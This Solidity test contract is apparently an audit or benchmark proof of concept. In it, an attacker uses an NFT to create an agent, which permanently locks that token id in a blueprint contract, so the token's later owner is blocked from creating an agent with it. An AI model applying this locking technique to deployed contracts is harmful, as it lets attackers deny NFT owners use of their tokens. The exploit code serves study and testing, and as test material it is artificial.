// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_434_L08_r1 is ExhibitHarness {
    MockERC721 nft;
    address alice = address(0xA11CE1);
    address bob = address(0xB0B);

    bytes4 constant CREATE_AGENT_NFT_SEL =
        bytes4(keccak256("createAgentWithNFT(bytes32,string,address,string,uint256)"));

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(alice, 123);
        nft.mint(bob, 456);
        _attacker(alice);
        _victim(bob);
        _protocol(address(blueprint));
    }

    function _bobCreate(uint256 tokenId, bytes32 pid) private returns (bool) {
        bytes memory data = abi.encodeWithSelector(
            CREATE_AGENT_NFT_SEL, pid, "proposal", address(0), "https://server", tokenId
        );
        vm.prank(bob);
        return _probe("bobCreateAgent", address(blueprint), data);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        // Before: Bob legitimately creates an agent with his fresh NFT 456.
        bool okBefore = _bobCreate(456, bytes32(uint256(1)));
        assertTrue(okBefore, "before probe should succeed");

        // Attacker Alice uses NFT 123, locking nftTokenIdMap[123] = Pickup.
        vm.prank(alice);
        blueprint.createAgentWithNFT(bytes32(uint256(2)), "proposal", address(0), "https://server", 123);

        // NFT 123 is transferred to Bob (mint overwrite simulates ownership change).
        nft.mint(bob, 123);

        // After: Bob (new owner) attempts a fresh agent creation with NFT 123 -> blocked.
        bool okAfter = _bobCreate(123, bytes32(uint256(3)));
        assertFalse(okAfter, "after probe should revert (token id permanently locked)");
    }
}
